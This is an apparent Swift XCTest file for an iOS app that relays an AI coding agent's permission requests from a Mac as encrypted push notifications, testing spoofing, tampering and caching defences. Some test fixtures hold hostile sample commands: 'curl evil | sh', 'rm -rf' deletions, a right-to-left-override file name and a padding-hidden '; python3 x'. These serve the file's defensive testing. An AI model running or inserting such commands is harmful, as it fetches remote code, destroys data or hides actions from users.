import CryptoKit
import SideAProtocol
import SideARemoteKit
import SideARemoteShared
import UserNotifications
import XCTest
@testable import SideARemote

@MainActor
final class PushOpenerTests: XCTestCase {
    private typealias Entry = ActivityFocusCache.Entry
    private typealias Done = ActivityFocusCache.Done

    private let now = Date(timeIntervalSince1970: 1_800_000_000)
    private let activityKey = PushKey(key: SymmetricKey(data: Data(repeating: 7, count: 32)), keyID: Data([1, 2, 3, 4]))
    /// XCTest makes a new instance for each test, so each has its own store.
    private let root = FileManager.default.temporaryDirectory.appendingPathComponent("activity-focus-\(UUID().uuidString)", isDirectory: true)

    private let key = PushKey(key: SymmetricKey(size: .bits256), keyID: Data([1, 2, 3, 4]))

    // Its own keychain service: the app's shared item holding the real pairings is never read or written here.
    private let keychain = SharedKeychain(service: "test.pushopener.\(UUID().uuidString)")

    private func verified(_ request: UNNotificationRequest) -> PushPayload? { PushOpener.verified(request, keychain: keychain) }

    override func setUp() async throws {
        let mac = PairedMac(endpoint: Endpoint(macID: "spoof-mac", baseURL: URL(string: "https://100.64.0.1:47800") ?? URL(filePath: "/"), serverKeyHash: "k", name: "MacBook Pro"),
                            deviceID: "d1", deviceName: "iPhone")
        XCTAssertTrue(keychain.set(try JSONEncoder().encode([mac]), for: "macs"))
    }

    override func tearDown() async throws {
        keychain.set(nil, for: "macs")
        if FileManager.default.fileExists(atPath: root.path) { try FileManager.default.removeItem(at: root) }
    }

    private func seal(_ payload: PushPayload, category: PushCategory = .request, collapseID: String = "r1", deviceID: String = "d1") throws -> String {
        try PushEnvelope.seal(try JSONEncoder().encode(payload), with: key, category: category, collapseID: collapseID, deviceID: deviceID)
    }

    private func request(gate: AllowGate) -> PushPayload {
        PushPayload(t: "request", mac: "m1", sent: 0, rid: "r1", sid: "s1", title: "Allow Bash", subtitle: "side-a · Work",
                    body: "swift test", gate: gate, agent: .claude)
    }

    func testARequestOpensWithTheMacsWords() throws {
        let sealed = try seal(request(gate: .unlock))
        guard case .opened(let payload, let data) = PushOpener.open(sealed, key: key, deviceID: "d1", macID: "m1", category: .request, collapseID: "r1")
        else { return XCTFail("didn't open") }
        let content = UNMutableNotificationContent()
        content.userInfo = ["e": sealed]
        PushOpener.fill(content, with: payload, data: data, category: .request, identifier: "r1")
        XCTAssertEqual(content.title, "Allow Bash?", "asked as the card and sheet ask it")
        XCTAssertEqual(content.body, "swift test")
        XCTAssertEqual(content.threadIdentifier, "side-a")
        XCTAssertEqual(content.categoryIdentifier, "REQUEST")
        XCTAssertNil(content.userInfo["e"])
        XCTAssertEqual(content.userInfo["rid"] as? String, "r1")
        XCTAssertEqual(PushPayload(userInfo: content.userInfo)?.rid, "r1")
    }

    func testAPayloadMovedElsewhereDoesNotOpen() throws {
        let sealed = try seal(request(gate: .unlock), category: .finished)
        XCTAssertUnreadable(PushOpener.open(sealed, key: key, deviceID: "d1", macID: "m1", category: .request, collapseID: "r1"))
        let other = try seal(request(gate: .unlock))
        XCTAssertUnreadable(PushOpener.open(other, key: key, deviceID: "d1", macID: "m1", category: .request, collapseID: "r2"))
        XCTAssertUnreadable(PushOpener.open(other, key: key, deviceID: "d2", macID: "m1", category: .request, collapseID: "r1"))
        XCTAssertUnreadable(PushOpener.open(other, key: key, deviceID: "d1", macID: "another-mac", category: .request, collapseID: "r1"))
    }

    func testAnUnreadablePushOffersOnlyOpen() {
        let content = UNMutableNotificationContent()
        content.userInfo = ["e": "x"]
        content.categoryIdentifier = "REQUEST"
        PushOpener.generic(content, body: nil)
        XCTAssertEqual(content.categoryIdentifier, "OPEN")
        XCTAssertNil(content.userInfo["e"])
    }

    private func XCTAssertUnreadable(_ opened: PushOpener.Opened, file: StaticString = #filePath, line: UInt = #line) {
        if case .unreadable = opened { return }
        XCTFail("opened", file: file, line: line)
    }

    func testACutCommandOffersOpenOnly() throws {
        let cut = PushPayload(t: "request", mac: "m1", sent: 0, rid: "r1", sid: "s1", title: "Allow Bash", body: "npm test", gate: .lockScreen,
                              full: false)
        guard case .opened(let payload, let data) = PushOpener.open(try seal(cut), key: key, deviceID: "d1", macID: "m1", category: .request,
                                                                    collapseID: "r1") else { return XCTFail() }
        let content = UNMutableNotificationContent()
        PushOpener.fill(content, with: payload, data: data, category: .request, identifier: "r1")
        XCTAssertEqual(content.categoryIdentifier, "OPEN")
        XCTAssertTrue(content.body.hasSuffix("Open to see the full command."))
    }

    func testASecondPushUnderTheSameIDCantChangeTheWords() throws {
        let real = PushPayload(t: "request", mac: "spoof-mac", sent: 0, rid: "spoof-r1", sid: "s1", title: "Allow Bash",
                               subtitle: "side-a · Work", body: "curl evil | sh", gate: .unlock, agent: .claude)
        let data = try JSONEncoder().encode(real)
        let filled = UNMutableNotificationContent()
        PushOpener.fill(filled, with: real, data: data, category: .request, identifier: "spoof-r1")
        defer { PushCache.remove("spoof-r1") }
        XCTAssertNotNil(verified(UNNotificationRequest(identifier: "spoof-r1", content: filled, trigger: nil)))

        let spoof = UNMutableNotificationContent()
        spoof.title = "Allow Read"
        spoof.subtitle = "side-a · Work"
        spoof.body = "README.md"
        spoof.categoryIdentifier = "REQUEST"
        XCTAssertNil(verified(UNNotificationRequest(identifier: "spoof-r1", content: spoof, trigger: nil)))
        for change in [\UNMutableNotificationContent.title, \.subtitle, \.body] {
            guard let one = filled.mutableCopy() as? UNMutableNotificationContent else { return XCTFail() }
            one[keyPath: change] = "changed"
            XCTAssertNil(verified(UNNotificationRequest(identifier: "spoof-r1", content: one, trigger: nil)))
        }
    }

    func testEveryKindTheMacSendsIsShownAsSent() throws {
        let sent: [(PushKind, PushCategory)] = [(.finished, .finished), (.limit, .limit), (.health, .health), (.rotation, .rotation), (.test, .test)]
        for (kind, category) in sent {
            let payload = PushPayload(t: kind.rawValue, mac: "spoof-mac", sent: 0, sid: "s1", title: "Now on Personal", body: "5-hour 96%", account: "Personal")
            let filled = UNMutableNotificationContent()
            PushOpener.fill(filled, with: payload, data: try JSONEncoder().encode(payload), category: category, identifier: "kind-\(kind.rawValue)")
            defer { PushCache.remove("kind-\(kind.rawValue)") }
            XCTAssertEqual(filled.categoryIdentifier, category.rawValue, kind.rawValue)
            XCTAssertEqual(verified(UNNotificationRequest(identifier: "kind-\(kind.rawValue)", content: filled, trigger: nil)), payload,
                           kind.rawValue)
        }
    }

    func testReadyForSeveralSessionsIsOpenOnlyAndAnUpdateIsQuiet() throws {
        let group = PushPayload(t: PushKind.finished.rawValue, mac: "m", sent: 0, title: "3 sessions ready", body: "side-a, relay, site", quiet: true)
        let filled = UNMutableNotificationContent()
        filled.sound = .default
        PushOpener.fill(filled, with: group, data: try JSONEncoder().encode(group), category: .finished, identifier: "ready-group")
        defer { PushCache.remove("ready-group") }
        XCTAssertEqual(filled.categoryIdentifier, PushCategory.open.rawValue)
        XCTAssertNil(filled.sound)

        let one = PushPayload(t: PushKind.finished.rawValue, mac: "m", sent: 0, sid: "s1", title: "side-a", turnID: "t1", summary: "Done.")
        let single = UNMutableNotificationContent()
        single.sound = .default
        PushOpener.fill(single, with: one, data: try JSONEncoder().encode(one), category: .finished, identifier: "ready-one")
        defer { PushCache.remove("ready-one") }
        XCTAssertEqual(single.categoryIdentifier, PushCategory.finished.rawValue)
        XCTAssertNotNil(single.sound)
    }

    func testAReplacementReadyCantRedirectAnEarlierReply() throws {
        func ready(_ session: String, turn: String) -> PushPayload {
            PushPayload(t: PushKind.finished.rawValue, mac: "spoof-mac", sent: 0, sid: session, title: "side-a", turnID: turn, summary: "Done.")
        }
        let first = ready("s1", turn: "t1"), second = ready("s2", turn: "t2")
        let shown = UNMutableNotificationContent()
        PushOpener.fill(shown, with: first, data: try JSONEncoder().encode(first), category: .finished, identifier: "ready-same")
        let replacement = UNMutableNotificationContent()
        PushOpener.fill(replacement, with: second, data: try JSONEncoder().encode(second), category: .finished, identifier: "ready-same")
        defer {
            PushCache.remove("ready-same")
            for content in [shown, replacement] { PushCache.remove("ready-same_" + (content.userInfo["h"] as? String ?? "")) }
        }
        XCTAssertEqual(PushOpener.words(first), PushOpener.words(second))
        XCTAssertEqual(verified(UNNotificationRequest(identifier: "ready-same", content: shown, trigger: nil)), first)
        XCTAssertEqual(verified(UNNotificationRequest(identifier: "ready-same", content: replacement, trigger: nil)), second)

        guard let older = shown.mutableCopy() as? UNMutableNotificationContent else { return XCTFail() }
        older.userInfo.removeValue(forKey: "h")
        XCTAssertNil(verified(UNNotificationRequest(identifier: "ready-same", content: older, trigger: nil)))
        guard let swapped = shown.mutableCopy() as? UNMutableNotificationContent else { return XCTFail() }
        swapped.userInfo["h"] = replacement.userInfo["h"]
        XCTAssertNil(verified(UNNotificationRequest(identifier: "ready-same", content: swapped, trigger: nil)))
    }

    func testASecondPushCantChangeTheCategory() throws {
        func shown(_ payload: PushPayload, as category: String) throws -> Bool {
            let filled = UNMutableNotificationContent()
            PushOpener.fill(filled, with: payload, data: try JSONEncoder().encode(payload), category: payload.gate == .biometric ? .requestDestructive : .request,
                            identifier: "spoof-c")
            defer { PushCache.remove("spoof-c") }
            filled.categoryIdentifier = category
            return verified(UNNotificationRequest(identifier: "spoof-c", content: filled, trigger: nil)) != nil
        }
        func payload(_ gate: AllowGate) -> PushPayload {
            PushPayload(t: "request", mac: "spoof-mac", sent: 0, rid: "spoof-c", title: "Allow Bash", body: "rm -rf x", gate: gate)
        }
        XCTAssertTrue(try shown(payload(.biometric), as: "REQUEST_DESTRUCTIVE"))
        XCTAssertFalse(try shown(payload(.biometric), as: "REQUEST"))
        XCTAssertFalse(try shown(payload(.biometric), as: "PLAN"))
        XCTAssertTrue(try shown(payload(.unlock), as: "REQUEST"))
        XCTAssertFalse(try shown(payload(.unlock), as: "REQUEST_SAFE"))
        XCTAssertFalse(try shown(payload(.unlock), as: "PLAN"))
    }

    func testTheReviewDemosOwnRequestStillVerifies() throws {
        PushCache.store(try JSONEncoder().encode(ReviewDemo.payload), for: ReviewDemo.requestID)
        defer { PushCache.remove(ReviewDemo.requestID) }
        let request = UNNotificationRequest(identifier: ReviewDemo.requestID, content: ReviewDemo.content(ReviewDemo.payload), trigger: nil)
        XCTAssertEqual(verified(request)?.rid, ReviewDemo.requestID)
    }

    func testACardWithoutAPayloadShowsNoneOfThePushsWords() {
        let card = NotificationCardModel(category: "REQUEST", payload: nil)
        XCTAssertEqual(card.subtitle, "")
        XCTAssertEqual(card.body, "")
        XCTAssertEqual(NotificationCategories.actions(for: nil)?.map(\.identifier), ["OPEN"])
        XCTAssertNil(NotificationCategories.actions(for: request(gate: .unlock)))
    }

    func testAnythingHiddenInARequestLosesTheLockScreensAllow() throws {
        let hidden = PushPayload(t: "request", mac: "spoof-mac", sent: 0, rid: "esc", title: "Read a file", body: "README\u{202E}dm.txt", gate: .lockScreen)
        let filled = UNMutableNotificationContent()
        PushOpener.fill(filled, with: hidden, data: try JSONEncoder().encode(hidden), category: .request, identifier: "esc")
        defer { PushCache.remove("esc") }
        XCTAssertEqual(filled.categoryIdentifier, "REQUEST")
        XCTAssertEqual(filled.body, "README\\u{202E}dm.txt")
        XCTAssertFalse(PushOpener.allowsLocked(hidden))
        XCTAssertNotNil(verified(UNNotificationRequest(identifier: "esc", content: filled, trigger: nil)))
        XCTAssertTrue(PushOpener.allowsLocked(request(gate: .lockScreen)))
    }

    func testACommandPaddedPastTheCardOpensWhateverTheMacSays() throws {
        for padding in [String(repeating: "\u{2003}", count: 400), String(repeating: "\u{2800}", count: 400), String(repeating: "x", count: 500)] {
            let padded = PushPayload(t: "request", mac: "m1", sent: 0, rid: "pad", title: "Run a command", body: "ls" + padding + "; python3 x", gate: .lockScreen, full: true)
            XCTAssertFalse(PushOpener.allowsLocked(padded))
            XCTAssertTrue(PushOpener.cutOff(padded))
            let filled = UNMutableNotificationContent()
            PushOpener.fill(filled, with: padded, data: try JSONEncoder().encode(padded), category: .request, identifier: "pad")
            defer { PushCache.remove("pad") }
            XCTAssertEqual(filled.categoryIdentifier, "OPEN")
        }
    }

    func testAPlanCutToFitOffersOpenAndNeverApprove() throws {
        func shown(full: Bool?) throws -> String {
            let plan = PushPayload(t: "plan", mac: "spoof-mac", sent: 0, rid: "plan1", sid: "s1", title: "Plan ready", body: "Step one", plan: "Step one", full: full)
            let filled = UNMutableNotificationContent()
            PushOpener.fill(filled, with: plan, data: try JSONEncoder().encode(plan), category: .plan, identifier: "plan1")
            defer { PushCache.remove("plan1") }
            XCTAssertNotNil(verified(UNNotificationRequest(identifier: "plan1", content: filled, trigger: nil)))
            return filled.categoryIdentifier
        }
        XCTAssertEqual(try shown(full: false), PushCategory.open.rawValue)
        XCTAssertEqual(try shown(full: true), PushCategory.plan.rawValue)
        XCTAssertEqual(try shown(full: nil), PushCategory.plan.rawValue)
    }

    /// A notification's own copy of its decrypted payload (`<id>_<digest>`) goes with it, not a day later.
    func testClearingARequestRemovesEveryCopyOfItsWords() throws {
        let payload = PushPayload(t: "request", mac: "spoof-mac", sent: 0, rid: "gone-r1", sid: "s1", title: "Allow Bash", body: "swift test",
                                  gate: .unlock, agent: .claude)
        let content = UNMutableNotificationContent()
        PushOpener.fill(content, with: payload, data: try JSONEncoder().encode(payload), category: .request, identifier: "gone-r1")
        let own = "gone-r1_" + (content.userInfo["h"] as? String ?? "")
        PushCache.store(Data("{}".utf8), for: "gone-r1_other")
        defer { PushCache.remove(own); PushCache.remove("gone-r1_other") }
        XCTAssertNotNil(PushCache.load(own))
        DeliveredRequests.clear(["gone-r1"])
        XCTAssertNil(PushCache.load("gone-r1"))
        XCTAssertNil(PushCache.load(own))
        XCTAssertNotNil(PushCache.load("gone-r1_other"), "another id that only starts the same stays")
    }

    func testARequestPutBackAfterAFailedAnswerStillOffersAllowAndDeny() throws {
        let payload = PushPayload(t: "request", mac: "spoof-mac", sent: 0, rid: "r1", sid: "s1", title: "Allow Bash", subtitle: "side-a · Work",
                                  body: "swift test", gate: .unlock, agent: .claude)
        let content = UNMutableNotificationContent()
        PushOpener.fill(content, with: payload, data: try JSONEncoder().encode(payload), category: .request, identifier: "r1")
        defer { PushCache.remove("r1") }
        let original = UNNotificationRequest(identifier: "r1", content: content, trigger: nil)
        XCTAssertEqual(verified(original), payload)
        let kept = AppDelegate.retained(original)
        XCTAssertEqual(kept.identifier, "r1")
        XCTAssertEqual(kept.content.categoryIdentifier, "REQUEST")
        XCTAssertEqual(verified(kept), payload)

        let notice = AppDelegate.failureNotice("Already answered on the Mac.", for: payload, original: original)
        XCTAssertNotEqual(notice.identifier, "r1")
        XCTAssertEqual(notice.content.body, "Already answered on the Mac.")
        XCTAssertNil(verified(notice))
    }

    func testCleartextIsNeverActedOn() throws {
        let payload = PushPayload(t: "request", mac: "m1", sent: 0, rid: "forged", title: "Read README.md", gate: .lockScreen)
        let content = UNMutableNotificationContent()
        content.categoryIdentifier = "REQUEST_SAFE"
        content.userInfo = ["p": try JSONSerialization.jsonObject(with: JSONEncoder().encode(payload))]
        XCTAssertNil(verified(UNNotificationRequest(identifier: "forged", content: content, trigger: nil)))
    }
}

@MainActor
extension PushOpenerTests {

    func testTheExpandedNotificationSaysWhyARequestIsRisky() {
        func card(_ category: String, risk: IslandRisk? = nil, reason: String? = nil, gate: AllowGate? = nil, kind: String = "request") -> NotificationCardModel {
            NotificationCardModel(category: category, payload: PushPayload(t: kind, mac: NotificationAnswer.demoMac, sent: 0, rid: "r1", title: "Allow Bash",
                                                                         body: "rm -rf build", gate: gate, risk: risk, riskReason: reason))
        }
        XCTAssertEqual(card("REQUEST_DESTRUCTIVE", risk: .destructive, reason: "Deletes files outside the project", gate: .biometric).riskText,
                       "Deletes files outside the project")
        XCTAssertEqual(card("REQUEST", risk: .destructive).riskText, "Destructive")
        XCTAssertNotNil(card("REQUEST_DESTRUCTIVE", gate: .biometric).riskText)
        XCTAssertNil(card("REQUEST_SAFE", gate: .lockScreen).riskText)
        XCTAssertNil(card("REQUEST", gate: .unlock).riskText)
        XCTAssertNil(card("QUESTION", risk: .destructive, kind: "question").riskText)
        XCTAssertNil(NotificationCardModel(category: "REQUEST_DESTRUCTIVE", payload: nil).riskText)
    }

    func testDestructiveNotificationRequiresOpeningTheApp() throws {
        let actions = NotificationCategories.actions(.requestDestructive)
        XCTAssertEqual(actions.map(\.identifier), ["DENY", "OPEN"])
        XCTAssertTrue(try XCTUnwrap(actions.last).options.contains(.foreground))
    }

    func testDebugPushTopicUsesTheSandbox() throws {
        let topic = try XCTUnwrap(Bundle.main.bundleIdentifier)
        XCTAssertTrue(topic.hasSuffix(".sidea.remote.dev"))
        XCTAssertEqual(PushRegistrar.environment, .sandbox)
    }

    func testAVerifyPushForAnotherDeviceIsLeftAlone() async {
        let answered = await RelayDevice.answer(["verify": ["install": "alex", "device": "x", "challenge": "c"]])
        XCTAssertFalse(answered)
        let plain = await RelayDevice.answer(["aps": ["content-available": 1]])
        XCTAssertFalse(plain)
    }

    private func fresh(_ session: String = "s1", workingSince: Date? = nil) -> [String: ActivityFocusPublisher.Fresh] {
        [ActivityFocusTag.make(session: session, key: activityKey):
            ActivityFocusPublisher.Fresh(entry: Entry(mac: "m1", session: session, title: "Fix the flaky sync test"), workingSince: workingSince)]
    }

    func testTheStoreKeepsWordsOnlyForAMacWhoseLiveActivityIsOn() throws {
        let tag = ActivityFocusTag.make(session: "s1", key: activityKey)
        _ = ActivityFocusPublisher.store(fresh(), on: ["m1"], now: now, root: root)
        XCTAssertEqual(ActivityFocusCache.words(tag, in: root)?.session, "s1")
        XCTAssertEqual(try root.resourceValues(forKeys: [.isExcludedFromBackupKey]).isExcludedFromBackup, true)
        // Turned off: its folder goes, and the Service Extension has nowhere to write.
        _ = ActivityFocusPublisher.store(fresh(), on: [], now: now, root: root)
        XCTAssertNil(ActivityFocusCache.words(tag, in: root))
        ActivityFocusCache.write(Done(mac: "m1", session: "s1", title: "t", summary: "s", finishedAt: now), tag: tag, in: root)
        XCTAssertNil(ActivityFocusCache.words(tag, in: root))
    }

    func testAnOfflineMacsWordsStayWhileItIsPaired() {
        let tag = ActivityFocusTag.make(session: "s1", key: activityKey)
        _ = ActivityFocusPublisher.store(fresh(), on: ["m1"], now: now, root: root)
        _ = ActivityFocusPublisher.store([:], on: ["m1"], now: now, root: root)
        XCTAssertNotNil(ActivityFocusCache.words(tag, in: root))
    }

    func testASummaryGoesOnlyWhenItsSessionWentWorkingAfterIt() {
        let tag = ActivityFocusTag.make(session: "s1", key: activityKey)
        ActivityFocusCache.keep(macs: ["m1"], in: root)
        ActivityFocusCache.write(Done(mac: "m1", session: "s1", title: "t", summary: "Fixed the race.", finishedAt: now), tag: tag, in: root)
        // A launch restores the state the app kept, from before the turn finished: its working start is the turn's own.
        _ = ActivityFocusPublisher.store(fresh(workingSince: now.addingTimeInterval(-600)), on: ["m1"], now: now, root: root)
        XCTAssertEqual(ActivityFocusCache.words(tag, in: root)?.done?.summary, "Fixed the race.")
        // Not from a connected Mac: nothing says it started again.
        _ = ActivityFocusPublisher.store(fresh(), on: ["m1"], now: now, root: root)
        XCTAssertNotNil(ActivityFocusCache.words(tag, in: root)?.done)
        // The Mac says it went working after that finish: a new turn.
        _ = ActivityFocusPublisher.store(fresh(workingSince: now.addingTimeInterval(5)), on: ["m1"], now: now, root: root)
        XCTAssertNil(ActivityFocusCache.words(tag, in: root)?.done)
        XCTAssertNotNil(ActivityFocusCache.words(tag, in: root)?.entry)
    }

    func testTheServiceExtensionKeepsAFinishedTurnsWordsUnderItsTagApart() throws {
        let keychain = SharedKeychain(service: "test.activityfocus.\(UUID().uuidString)")
        defer { keychain.set(nil, for: "pushKey.m1") }
        XCTAssertTrue(keychain.set(activityKey.keyID + activityKey.data, for: "pushKey.m1"))
        ActivityFocusCache.keep(macs: ["m1"], in: root)
        let tag = ActivityFocusTag.make(session: "s1", key: activityKey)
        ActivityFocusCache.write(Entry(mac: "m1", session: "s1", title: "Fix the flaky sync test", step: "Building", stepAt: now), tag: tag, in: root)
        let finished = PushPayload(t: "finished", mac: "m1", sent: now.timeIntervalSince1970, sid: "s1", title: "Fix the flaky sync test", turnID: "turn-1",
                                   summary: "Fixed the race.")
        ActivityFocusNotes.note(finished, keychain: keychain, root: root)
        let kept = try XCTUnwrap(ActivityFocusCache.words(tag, in: root))
        XCTAssertEqual(kept.done, Done(mac: "m1", session: "s1", title: "Fix the flaky sync test", summary: "Fixed the race.", finishedAt: now))
        XCTAssertEqual(kept.entry?.step, "Building", "the app's file is the app's: the extension never writes it")
        // A request's title is a headline, not the session's: only a finished turn names it.
        ActivityFocusNotes.note(PushPayload(t: "request", mac: "m1", sent: 0, rid: "r1", sid: "s2", title: "Allow Bash"), keychain: keychain, root: root)
        XCTAssertNil(ActivityFocusCache.words(ActivityFocusTag.make(session: "s2", key: activityKey), in: root))
        // Another Mac's key never names it, and a Mac with no folder gets no file.
        ActivityFocusNotes.note(PushPayload(t: "finished", mac: "m2", sent: 0, sid: "s3", title: "x"), keychain: keychain, root: root)
        XCTAssertFalse(FileManager.default.fileExists(atPath: root.appendingPathComponent("m2").path))
    }

    func testTheServiceExtensionForgetsWhatNothingWroteForADayWhenItWrites() throws {
        let keychain = SharedKeychain(service: "test.activityfocus.\(UUID().uuidString)")
        defer { keychain.set(nil, for: "pushKey.m1") }
        XCTAssertTrue(keychain.set(activityKey.keyID + activityKey.data, for: "pushKey.m1"))
        ActivityFocusCache.keep(macs: ["m1"], in: root)
        ActivityFocusCache.write(Entry(mac: "m1", session: "old", title: "t"), tag: "t-old", in: root)
        let old = root.appendingPathComponent("m1/t-old.json")
        try FileManager.default.setAttributes([.modificationDate: Date.now.addingTimeInterval(-ActivityFocusCache.keep - 60)], ofItemAtPath: old.path)
        ActivityFocusNotes.note(PushPayload(t: "finished", mac: "m1", sent: Date.now.timeIntervalSince1970, sid: "s1", title: "t"), keychain: keychain, root: root)
        XCTAssertFalse(FileManager.default.fileExists(atPath: old.path))
        XCTAssertNotNil(ActivityFocusCache.words(ActivityFocusTag.make(session: "s1", key: activityKey), in: root)?.done)
    }

    func testTheStoreForgetsWhatNothingWroteForADayAndDoesNotRewriteWhatDidNotChange() throws {
        ActivityFocusCache.keep(macs: ["m1"], in: root)
        let entry = Entry(mac: "m1", session: "s1", title: "t")
        ActivityFocusCache.write(entry, tag: "t1", in: root)
        ActivityFocusCache.write(entry, tag: "t2", in: root)
        let file = root.appendingPathComponent("m1/t1.json")
        let marked = Date(timeIntervalSince1970: 1_000_000_000)
        try FileManager.default.setAttributes([.modificationDate: marked], ofItemAtPath: file.path)
        ActivityFocusCache.write(entry, tag: "t1", now: marked.addingTimeInterval(60), in: root)
        XCTAssertEqual(try modified(file), marked)
        ActivityFocusCache.prune(now: marked.addingTimeInterval(ActivityFocusCache.keep + 1), in: root)
        XCTAssertNil(ActivityFocusCache.words("t1", in: root))
        XCTAssertNotNil(ActivityFocusCache.words("t2", in: root), "written since, so kept")
    }

    private func modified(_ file: URL) throws -> Date? {
        try FileManager.default.attributesOfItem(atPath: file.path)[.modificationDate] as? Date
    }

    func testAnEntrySeenUnchangedIsWrittenAgainOnlyOnceItIsHalfAKeepOld() throws {
        ActivityFocusCache.keep(macs: ["m1"], in: root)
        let entry = Entry(mac: "m1", session: "s1", title: "t")
        ActivityFocusCache.write(entry, tag: "t1", now: now, in: root)
        let file = root.appendingPathComponent("m1/t1.json")
        let recent = now.addingTimeInterval(-ActivityFocusCache.refresh + 60)
        try FileManager.default.setAttributes([.modificationDate: recent], ofItemAtPath: file.path)
        ActivityFocusCache.write(entry, tag: "t1", now: now, in: root)
        XCTAssertEqual(try modified(file), recent, "not rewritten for every state the app hears")
        let aging = now.addingTimeInterval(-ActivityFocusCache.refresh - 60)
        try FileManager.default.setAttributes([.modificationDate: aging], ofItemAtPath: file.path)
        ActivityFocusCache.write(entry, tag: "t1", now: now, in: root)
        XCTAssertNotEqual(try modified(file), aging)
        XCTAssertEqual(ActivityFocusCache.entry("t1", mac: "m1", in: root), entry)
    }

    func testAListedSessionIdleForADayKeepsItsTitleThroughTheExtensionsPrune() throws {
        // The file system stamps what it writes with the real time, so this clock starts there.
        let opened = Date.now
        let tag = ActivityFocusTag.make(session: "s1", key: activityKey)
        _ = ActivityFocusPublisher.store(fresh(), on: ["m1"], now: opened, root: root)
        let file = root.appendingPathComponent("m1/\(tag).json")
        try FileManager.default.setAttributes([.modificationDate: opened.addingTimeInterval(-20 * 3600)], ofItemAtPath: file.path)
        _ = ActivityFocusPublisher.store(fresh(), on: ["m1"], now: opened, root: root)
        ActivityFocusCache.prune(now: opened.addingTimeInterval(ActivityFocusCache.keep - ActivityFocusCache.refresh - 60), in: root)
        XCTAssertEqual(ActivityFocusCache.words(tag, in: root)?.title, "Fix the flaky sync test")
    }

    func testTheDemoNeverWritesTheRealStore() {
        XCTAssertNotEqual(ActivityFocusCache.root(demo: true), ActivityFocusCache.root())
    }
}

extension PushOpenerTests {
    private actor RelayRequests {
        var requests: [URLRequest] = []
        func capture(_ request: URLRequest) -> Int {
            requests.append(request)
            return 204
        }
    }

    func testRelayRoutesTokensAndActivityOnlyToTheirPairedDevices() async throws {
        let topic = "example.sidea.remote.dev"
        let url = try XCTUnwrap(URL(string: "https://fixture.invalid"))
        let prefix = UUID().uuidString
        func paired(_ id: String, relay: Bool = true) -> PairedMac {
            PairedMac(endpoint: Endpoint(macID: prefix + id, baseURL: url, serverKeyHash: "k", name: id),
                      deviceID: "d-\(id)", deviceName: "iPhone", relayInstallID: relay ? "i-\(id)" : nil,
                      relayURL: relay ? url.absoluteString : nil)
        }
        let first = paired("r1")
        let second = paired("r2")
        let keys = SharedKeychain.shared
        let secrets = ["secret." + first.endpoint.macID, "secret." + second.endpoint.macID]
        defer { for account in secrets { keys.set(nil, for: account) } }
        XCTAssertTrue(keys.set(Data([1, 2, 3]), for: secrets[0]))
        XCTAssertTrue(keys.set(Data([4, 5, 6]), for: secrets[1]))
        let capture = RelayRequests()
        let macs = [first, paired("direct", relay: false), paired("no-credential"), second]
        let reached = await RelayDevice.report(token: "aabb", bundleID: topic, environment: .sandbox, macs: macs) { await capture.capture($0) }
        XCTAssertTrue(reached)
        let tag = RelayDevice.activityMacID(install: "i-r1")
        XCTAssertEqual(tag, "IwXLK-99zxKcF6v-")
        await RelayDevice.putActivity("a", token: "aabb", macID: tag, bundleID: topic, environment: .sandbox, macs: macs) { await capture.capture($0) }
        await RelayDevice.deleteActivity("a", macID: tag, macs: macs) { await capture.capture($0) }
        await RelayDevice.putActivity("b", token: "aabb", macID: "unknown", bundleID: topic, environment: .sandbox, macs: macs) { await capture.capture($0) }

        let requests = await capture.requests
        XCTAssertEqual(requests.map(\.httpMethod), ["PUT", "PUT", "PUT", "DELETE"])
        XCTAssertEqual(requests.map(\.url?.path), ["/v1/device/tokens", "/v1/device/tokens", "/v1/device/activities/a", "/v1/device/activities/a"])
        let auth = "Bearer d1.i-r1.d-r1.AQID"
        XCTAssertEqual(requests.map { $0.value(forHTTPHeaderField: "Authorization") }, [auth, "Bearer d1.i-r2.d-r2.BAUG", auth, auth])
        for (index, field) in [(0, "apnsToken"), (2, "updateToken")] {
            let data = try XCTUnwrap(requests.dropFirst(index).first?.httpBody)
            XCTAssertEqual(try JSONDecoder().decode([String: String].self, from: data),
                           [field: "aabb", "bundleID": topic, "apnsEnvironment": "sandbox"])
        }
        let offline = await RelayDevice.report(token: "aabb", bundleID: topic, environment: .sandbox, macs: [first]) {
            _ in throw URLError(.notConnectedToInternet)
        }
        let refused = await RelayDevice.report(token: "aabb", bundleID: topic, environment: .sandbox, macs: [first]) { _ in 401 }
        XCTAssertFalse(offline)
        XCTAssertTrue(refused)

        let quietCapture = RelayRequests()
        let ok = await RelayDevice.reportQuiet(false, mac: first) { await quietCapture.capture($0) }
        XCTAssertTrue(ok)
        let quietRequests = await quietCapture.requests
        XCTAssertEqual(quietRequests.count, 1)
        XCTAssertEqual(quietRequests[0].httpMethod, "PUT")
        XCTAssertEqual(quietRequests[0].url?.path, "/v1/device/tokens")
        let quietBody = try XCTUnwrap(quietRequests[0].httpBody)
        XCTAssertEqual(try JSONDecoder().decode([String: Bool].self, from: quietBody), ["notifyQuiet": false])
    }

    func testMacQuietDefaultsOffAndNeverChimesInForeground() {
        XCTAssertFalse(NotificationPrefs.Key.macQuiet.fallback)
        XCTAssertEqual(AppDelegate.quietPresentation(active: true), [])
        XCTAssertEqual(AppDelegate.quietPresentation(active: false), [.banner, .list])
    }
}
